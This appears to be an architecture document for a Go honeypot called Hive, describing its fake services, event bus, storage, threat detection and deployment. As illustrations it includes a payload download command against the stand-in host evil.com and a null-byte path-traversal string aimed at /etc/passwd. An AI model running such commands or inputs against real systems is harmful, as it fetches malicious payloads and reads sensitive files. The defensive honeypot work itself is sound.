# Architecture

## High Level Architecture

```
                    ┌─────────────────────────────────────────────┐
    Attackers       │              Hive Backend                   │
                    │                                             │
  ┌──────┐         │  ┌──────┐  ┌──────┐  ┌──────┐  ┌──────┐   │
  │ SSH  │────2222──│──│ sshd │  │ httpd│  │ ftpd │  │ smbd │   │
  │Client│         │  └──┬───┘  └──┬───┘  └──┬───┘  └──┬───┘   │
  └──────┘         │     │         │         │         │        │
  ┌──────┐         │  ┌──┴───┐  ┌──┴───┐                        │
  │MySQL │────3307──│──│mysqld│  │redisd│                        │
  │Client│         │  └──┬───┘  └──┬───┘                        │
  └──────┘         │     │         │                             │
                   │     ▼         ▼                             │
                   │  ┌─────────────────┐                        │
                   │  │    Event Bus    │  (fan-out pub/sub)     │
                   │  │  topic: all     │                        │
                   │  └────────┬────────┘                        │
                   │           │                                 │
                   │     ┌─────┴─────┐                           │
                   │     │ Processor │  (4 worker goroutines)    │
                   │     │ ┌───────┐ │                           │
                   │     │ │GeoIP  │ │  enrich with location     │
                   │     │ │MITRE  │ │  detect techniques        │
                   │     │ └───────┘ │                           │
                   │     └──┬─────┬──┘                           │
                   │        │     └────────────────┐             │
                   │  ┌─────┴───────────┐  ┌───────┴────────┐    │
                   │  │      Feed       │  │    Records     │    │
                   │  └───┬─────────┬───┘  └───────┬────────┘    │
                   │      │         │        ┌─────┴─────┐       │
                   │      │   ┌─────┴─────┐  │  Storage  │       │
                   │      │   │ Forwarder │  │   IOCs    │       │
                   │      │   │ to Redis  │  │   Store   │       │
                   │      │   └───────────┘  └───────────┘       │
                   │  ┌───┴─────────────┐                        │
                   │  │   WebSocket     │  /ws/events            │
                   │  │   REST API      │  Chi router :8000      │
                   │  └─────────────────┘                        │
                   └──────────────┬──────────────────────────────┘
                                  │
                   ┌──────────────┴──────────────────┐
                   │         Frontend                │
                   │   React 19 + TypeScript         │
                   │   ┌────────────────────┐        │
                   │   │ Dashboard          │        │
                   │   │ Event Table        │        │
                   │   │ Session Replay     │        │
                   │   │ MITRE Heatmap      │        │
                   │   │ Intel Export       │        │
                   │   └────────────────────┘        │
                   └─────────────────────────────────┘
```

## Component Breakdown

### Honeypot Services (`internal/sshd/`, `httpd/`, etc.)

Each service implements the `types.Service` interface with two methods: `Name()` and `Start(ctx)`. They accept connections on their configured port, speak enough protocol to sustain interaction, and publish events to the event bus. None of them touch the database directly.

The five raw TCP services share one accept loop, `netutil.ListenAndServe` in `internal/netutil/serve.go`. It runs every connection in its own goroutine behind a panic guard. All six honeypots live in one process, so input that breaks one protocol parser must not end the others.

The same loop decides how long a client may keep a connection. The handler gets a `netutil.Conn`, which ends the connection if the client has not logged in after one minute. That limit counts from the start, because a client that sends one byte now and then never looks idle. After the login only silence counts: 30 minutes for SSH (`ssh.timeout`) and 5 minutes for FTP, MySQL, and Redis (`timeouts.idle`). SMB has no login and gets ten seconds for the whole exchange. A client that keeps talking could still hoard connections, so one address can have ten open per service.

The SSH service is the most complex, with an in-memory filesystem, 25+ fake commands, session recording in asciicast format, and MOTD banners that mimic real Ubuntu servers. The SMB service is the simplest: it reads one NetBIOS frame, sends a negotiate response, and closes. The HTTP service uses the server in Go's `net/http`. That server refuses broken requests on its own, and recording those as well takes some extra work (see [03-IMPLEMENTATION.md](./03-IMPLEMENTATION.md#building-the-http-honeypot)).

### Event Publisher (`internal/event/publisher.go`)

Services do not write to the bus directly. `event.New` builds an event from a session, so addresses and ports are always filled in, and `Publisher.Publish` puts it on the bus.

`Publish` also protects the queue behind the bus. Without a limit, one client that sends 100,000 Redis commands per second fills it at once, and the login of another attacker finds no room. Each address therefore has a budget of 200 events at once and 50 per second after that, and a large event costs more than one. An event over the budget is still published, but then `Publish` holds up the service until the budget has recovered. Only the client that floods gets slower answers, and every command that it gets an answer to is recorded.

A client can also send its commands and hang up without waiting for a reply. `netutil.Conn` notices that when a write fails, and the accept loop then ends the context that the handler passes to `Publish`. There is nobody left to slow down, so the service records what the budget still covers, which is the whole script of an ordinary bot, and ends the session. Without that, a client that floods and leaves would keep its session busy for hours.

SSH needs one more rule, because a client can mark a request as one that wants no reply. The service then writes nothing, so no write can fail and show that the client has left. It therefore never waits on behalf of such a request. If the budget is used up, it closes the connection.

### Event Bus (`internal/event/bus.go`)

The bus is the central nervous system. Every service publishes events to named topics (auth, command, connect, scan, exploit, file). Subscribers receive events on buffered channels. The bus never blocks: if a subscriber's channel is full, the event is dropped rather than back-pressuring the producer. A channel is also full once it holds 32 MiB of captured data, because the attacker decides how large an event gets.

This design means a slow WebSocket client or a backed-up database writer can never slow down the honeypot services themselves. Attackers get a responsive experience, which keeps them engaged longer and produces more intelligence.

### Event Processor (`internal/event/processor.go`)

A pool of worker goroutines consumes events from the bus and adds what is known about them:

1. GeoIP lookup adds country, city, ASN, and coordinates to each event's source IP, unless the address is a private one or the databases are missing
2. MITRE technique detector evaluates both single-event rules (event types and command patterns) and multi-event sliding windows (brute force detection), returning fully populated `MITREDetection` objects with tactic, confidence, and evidence already filled in
3. The enriched event is published on two more buses, the feed and the records, both described below

The bus hands the same event to every subscriber, so a worker enriches its own copy. The content of an upload is part of the records only. It never goes to the dashboard or the Redis stream.

### Event Feed (`internal/event/forwarder.go`)

The feed is a second `event.Bus` that carries processed events. Every WebSocket client subscribes to it, and so does the forwarder, which copies events to the Redis stream. Each subscriber has its own queue. When Redis is slow or down, only the forwarder's queue fills up, while storage and the dashboard carry on.

### Event Storage (`internal/event/storage.go`)

The records are a third `event.Bus`, with one subscriber. Its four workers can wait for the database for as long as it takes, and nobody else has to. For every event, the IOC extractor finds the indicators in it and names the attacker's tool. Then up to six things are stored: the event itself, one `mitre_detections` row per detected technique, a `credentials` row for auth events (username, password, auth method extracted from `ServiceData`), a `captured_files` row for an upload, the extracted `iocs`, and an `attackers` upsert (incrementing the event count, updating last-seen, the tool family, and the location).

`SaveRecord` in `internal/store/record.go` writes all of them in one transaction, which begins with the event. If an event with its ID is there already, the whole record was stored before, and nothing happens. So a record can be sent again whenever nobody knows whether it arrived.

If the network cuts a connection without a word, PostgreSQL keeps the transaction open, and with it the lock on the event. The next try waits for that lock. With `tcp_keepalives_idle` and its two siblings, the server asks the other side whether it is still there, and ends the session when three questions got no answer, 25 seconds after the last sign of life. A proxy in between can answer for a client that is gone. For that case, `idle_in_transaction_session_timeout` ends a transaction that has been silent for 30 seconds. If the server gives up a living one by mistake, it is sent again.

The parts travel together, which saves a round trip for each. Attackers choose most of what they hold, though, and one part that PostgreSQL refuses must not take the others along. In that case the record is written again with a savepoint for each part, the refused one is logged, and the others are kept.

### Storage Layer (`internal/store/`)

PostgreSQL stores all persistent data: events, sessions, attackers, credentials, captured files, IOCs, and MITRE detections. The schema uses monthly range partitioning on the events, sessions, and credentials tables for efficient time-range queries. A partitioned table rejects a row that has no partition, so `EnsurePartitions` creates the partitions for the current month and the two after it. `serve` calls it at startup and then once a day, because a sensor can run for longer than three months. GIN indexes on JSONB fields and tags arrays enable fast filtering.

PostgreSQL stores no NUL byte, neither in text nor in JSONB, and rejects the whole row. Attackers send NUL bytes all the time, for example to cut off a file extension in `/../../etc/passwd%00.jpg`. The store therefore writes each one as the four characters `\x00`, which keeps the row and shows the trick.

A B-tree index has a limit as well. It rejects a row whose indexed value is longer than about 2,700 bytes. The `credentials` table has an index on the username, and the attacker decides how long that is. `indexedText` cuts it at 2,048 bytes, while the login event keeps the whole name.

The migrations are embedded in the binary, and `hive serve` applies the pending ones before it starts. It then writes its own row to the `sensors` table, which every session refers to.

An upload is stored in `captured_files` with its SHA-256 and MD5 hashes. Botnets send the same file thousands of times, so `InsertFile` keeps the content only with the first copy of a hash. Every later row still says who sent the file, when, and under which name.

Redis serves as the real-time streaming layer. Events are published to a Redis stream (XADD) with a configurable max length. External consumers can read from this stream independently of the dashboard.

### Intelligence Layer (`internal/intel/`, `internal/mitre/`)

The MITRE detector maintains per-IP state to detect multi-event patterns. It tracks authentication attempts in a sliding window (5 attempts in 5 minutes triggers brute force detection) and service connections (3 different services in 60 seconds triggers service scan detection, once per window). It forgets an address that has been silent for longer than these windows, so a scan from thousands of addresses does not fill the memory.

The IOC extractor pulls IP addresses, URLs, domains, and user-agent strings from event data. Extracted IOCs are deduplicated by type and value, with confidence scores based on how they were observed (exploit attempts get 95%, passive connections get 50%).

### GeoIP Databases (`internal/geo/`)

One database knows the location of an address and another one the network it belongs to. `KeepCurrent` downloads both from DB-IP and renews them when they are 30 days old. Hive takes care of that itself, as it does of the migrations and the partitions. A deployment therefore needs no extra container and no scheduled job, and a sensor outside Docker has locations as well.

Nothing depends on that download. The workers use the files that are there, and a new file takes the place of the old one between two lookups. Only a sensor that lacks one of the two files waits for it when it starts, for up to 30 seconds, because an event keeps the location that was known when it arrived.

MaxMind publishes its databases in the same format, with the same fields. If the directory contains one of them, hive uses it for its part, the locations or the networks, and leaves out that download. The other part still comes from DB-IP.

Both suppliers ask for a credit on every page that shows their data. The files in use cannot tell whose data a page shows, because it shows stored locations, and the owner of the sensor may have switched to other files since then. Before the first lookup in a database, hive therefore writes its source into the table `geo_sources`. The dashboard gets the credits for everybody in that table from `/api/geo/credits`. Rolling back the migration that creates the table leaves it in place, because the locations stay as well and still need their credit.

### Dashboard API (`internal/api/`)

A Chi-based HTTP server exposes REST endpoints for the frontend and a WebSocket endpoint for real-time streaming. The WebSocket handler subscribes to the feed and forwards events as JSON frames. The REST endpoints query PostgreSQL through the store interface.

A database can be stopped, and it can also hang, which looks like a query that never ends. So `answerWithin` gives every REST request ten seconds for all that it asks of the database, waiting for a free connection included. `Explains` in `internal/outage` tells an outage from a mistake in a query, and the answer to an outage is a 503 with `the database does not answer`. `/api/health` names an outage too, but stays a 200: the honeypots themselves are up, and restarting them would not bring the database back.

## Data Flow

A complete data flow from attacker action to dashboard display:

```
1. Attacker runs `wget http://evil.com/bot.sh` in SSH shell

2. sshd/shell.go reads the line
   - Publishes Event{EventType: EventCommand, ServiceData: {"command": "wget ..."}}
   - DispatchCommand in sshd/commands.go calls cmdDownload(), which answers that the host cannot be resolved
   - Everything written to the attacker's terminal also goes to the asciicast recorder

3. Event Bus delivers it to the processor's worker pool

4. Processor pipeline:
   a. GeoIP: resolves source IP to country/city/ASN
   b. MITRE detector: classifyCommand() finds the program "wget" -> T1059.004 (Unix Shell) and T1105 (Ingress Tool Transfer), each returned as a full MITREDetection object
   c. Publishes the enriched event on the feed and on the records

5. Storage takes it from the records:
   a. IOC extractor: source IP, URL http://evil.com/bot.sh, domain evil.com
   b. One transaction: INSERT events; INSERT mitre_detections (two rows); UPSERT iocs (three rows); UPSERT attackers (increment event count)

6. Feed fans out to its subscribers
   - WebSocket handler pushes a JSON event to each connected dashboard client
   - Forwarder runs XADD on the honeypot:events stream

7. Dashboard updates
   - React frontend receives via zustand WebSocket store
   - Event appears in live feed component
   - Stats auto-refresh via TanStack Query polling
```

## Design Patterns

### Fan-out Pub/Sub

The event bus uses fan-out: every published event goes to every subscriber whose topic filter matches. This is intentionally simple. There is no message acknowledgment, no replay, and no persistence in the bus itself. The bus is a coordination mechanism, not a message queue.

Trade-off: dropped events under load. The budget per address keeps a single client from filling a buffer, but many clients together, or a slow disk, still can. Then the bus drops events for that subscriber. It counts them, and a warning in the log says every ten seconds how many were lost, so that a gap in the data is never silent.

An outage of PostgreSQL does not make a gap by itself. `Outlast` in `internal/outage` repeats a write until the server takes it. The first try gets 30 seconds, and one that runs out of time gives the next twice as much, so a captured file also gets through a slow line. Everything behind it waits in memory: up to 10,000 events, and the start and end of up to 5,000 sessions. Meanwhile the live view and the Redis stream go on, because they have queues of their own. So a restart of the database costs nothing. If it stays away for longer, the queue fills up, and then the same warning counts what is lost.

### Interface-based Dependency Injection

The processor depends on interfaces (`GeoResolver`, `TechniqueDetector`), and so do storage (`Intelligence`, `DataStore`) and the forwarder (`EventStreamer`), not on concrete types. Most of them have a single method, such as `SaveRecord` of `DataStore`. Each component can be tested independently with mock implementations, and each interface is defined in the consuming package (`internal/event/`) so the dependency arrow points inward — concrete store types in `internal/store/` satisfy the interface without importing the event package.

### Service Interface Pattern

All six honeypots and the API server implement the same two-method interface. The serve command creates them conditionally based on config flags and runs them all in an errgroup. Adding a new honeypot means implementing `Name()` and `Start(ctx)` and registering it in serve.go.

## Data Models

### Event (the core type)

Every interaction produces an Event. It carries a service type, event type, source IP, session ID, and a `ServiceData` field (JSON) for protocol-specific data. SSH commands, HTTP headers, FTP paths, and MySQL queries all go into ServiceData.

### Session

Groups events from a single attacker connection. Tracks start/end times, command count, login status, and MITRE techniques detected. SSH sessions can last minutes and produce dozens of events. Every HTTP request is a session of its own. Sessions and attackers also have a `threat_score`, which stays 0 until you build the scoring engine in [Challenge 5](./04-CHALLENGES.md#challenge-5-session-threat-scoring).

### Attacker

Aggregates data across all sessions from a single IP. Tracks first/last seen timestamps, total events, geo information, and the tool family that was detected last (hydra, nmap, metasploit, etc.).

## Design Decisions

**Raw protocol implementations over libraries**: MySQL, FTP, and Redis use hand-written wire protocol handlers instead of go-mysql, goftp, or redcon libraries. This gives full control over what data is captured and avoids coupling to library APIs that may change. It also gives full control over limits. The client chooses every length in these protocols, so the honeypot checks each one before it loops, allocates, or indexes with it. It also makes the code more educational since you see exactly what bytes go over the wire.

**Accept-all authentication**: SSH, FTP, and MySQL accept any credentials, and the WordPress form reacts as if the login had worked. Redis and phpMyAdmin refuse, because they have little to offer after a login: a Redis server without a password answers `AUTH <password>` with an error, and the fake phpMyAdmin denies access. Both still record what was tried. The alternative, selective acceptance, would capture fewer credential pairs and potentially discourage attackers from continuing. Cowrie is almost as open: its default list accepts any login, except for `root` with a few passwords such as `root` and `123456`.

**Monthly partitioning without TimescaleDB**: Plain PostgreSQL range partitioning keeps the Docker setup simple (standard postgres:18-alpine image). TimescaleDB would add better automatic partition management and continuous aggregates but requires a custom Docker image.

**SMB negotiate-only**: A full SMB2 implementation would require 15+ message types across session setup, tree connect, create, read, write, and close. The negotiate phase alone captures scanning activity (the primary signal from SMB honeypots) and tool identification via dialect negotiation.

## Deployment Architecture

```
┌─────────────────────────────────────────────────┐
│  Docker Compose                                  │
│                                                  │
│  ┌──────────┐  ┌──────────┐  ┌──────────────┐  │
│  │PostgreSQL│  │  Redis   │  │   Backend    │  │
│  │  :5432   │  │  :6379   │  │ :2222 (SSH)  │  │
│  │          │  │ (infra)  │  │ :8080 (HTTP) │  │
│  └──────────┘  └──────────┘  │ :2121 (FTP)  │  │
│                               │ :4450 (SMB)  │  │
│  ┌──────────────────────┐    │ :3307 (MySQL)│  │
│  │     Frontend         │    │ :6380 (Redis)│  │
│  │  nginx + React SPA   │    │ :8000 (API)  │  │
│  │        :80           │    └──────────────┘  │
│  └──────────────────────┘                       │
└─────────────────────────────────────────────────┘
```

These are the ports inside the containers. `compose.yml` publishes the honeypots and the frontend on other host ports. PostgreSQL, the infra Redis and the API are not published. The dashboard reaches the API through nginx.

The dashboard is on port 7119 of the loopback address, because it has no login and shows captured passwords. nginx passes on the `Host` header with its port. The WebSocket handler compares it with the `Origin` header, and only pages from the dashboard itself or from an address in `HIVE_CORS_ORIGINS` may open the live feed.

FTP is the one service that needs more than one port. A client opens a second connection for every transfer, to a port that the server chooses and tells it. `compose.yml` therefore publishes a small range, 21280-21299, under the same numbers inside and outside the container. The range lies below 30000 for a reason. On a host that runs Kubernetes, the ports from 30000 on can be redirected to a pod although nothing seems to listen on them, and from 32768 on Linux hands ports out for outgoing connections.

The infra Redis on port 6379 (internal only) holds the event stream and nothing else. The honeypot Redis on port 6380 (exposed) is the redisd service that attackers connect to. These are completely separate concerns.

## Limitations

- No TLS termination for honeypot services (attackers connecting via HTTPS see a plaintext HTTP server)
- No distributed deployment (single-sensor architecture, no multi-node coordination)
- SMB captures connection metadata but no file operation data
- No malware analysis (captured files are stored but not detonated or scanned)
